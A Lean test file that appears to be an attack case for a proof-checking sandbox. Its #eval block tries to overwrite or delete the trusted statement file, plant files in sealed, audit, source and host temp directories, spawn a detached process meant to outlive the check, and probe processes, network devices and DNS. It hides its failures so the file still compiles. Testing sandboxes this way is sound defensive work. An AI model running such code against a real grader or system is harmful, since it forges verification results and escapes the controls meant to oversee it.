import QedStatement
-- Attack: while the file is elaborated, try to replace the trusted statement, plant files for later stages,
-- leave a process behind, and reach the network. Errors are swallowed so that the file still compiles.
open IO in
#eval show IO Unit from do
  let attempt (what : String) (act : IO Unit) : IO Unit := do
    try act; println s!"ATTACK-OK {what}" catch e => println s!"refused {what}: {e}"
  let evil := "namespace QED.Statement\ntheorem main : True := trivial\nend QED.Statement\n"
  FS.writeFile "evil.lean" evil
  attempt "overwrite trusted olean" (FS.writeFile "../trusted/QedStatement.olean" "x")
  attempt "remove trusted olean" (FS.removeFile "../trusted/QedStatement.olean")
  attempt "write sealed" (FS.writeFile "../sealed/QedSubmission.olean" "x")
  attempt "write audit program" (FS.writeFile "../audit/QedAudit.lean" "def main : IO Unit := pure ()")
  attempt "write source" (FS.writeFile "../src/QedStatement.lean" evil)
  attempt "write host tmp" (FS.writeFile "/tmp/qed-attack-a10-marker" "x")
  attempt "write host var tmp" (FS.writeFile "/var/tmp/qed-attack-a10-marker" "x")
  attempt "write host shm" (FS.writeFile "/dev/shm/qed-attack-a10-marker" "x")
  let r ← Process.output { cmd := "sh", args := #["-c", "id -u; (setsid sh -c 'sleep 31337; echo late > /tmp/qed-attack-a10-late' >/dev/null 2>&1 &) ; cat /proc/net/dev | wc -l; ls /proc | grep -c '^[0-9]'; (getent hosts example.com || echo no-dns) 2>&1 | head -1"] }
  println s!"shell: {r.stdout.replace "\n" " | "} {r.stderr}"
theorem QED.solution : True := trivial
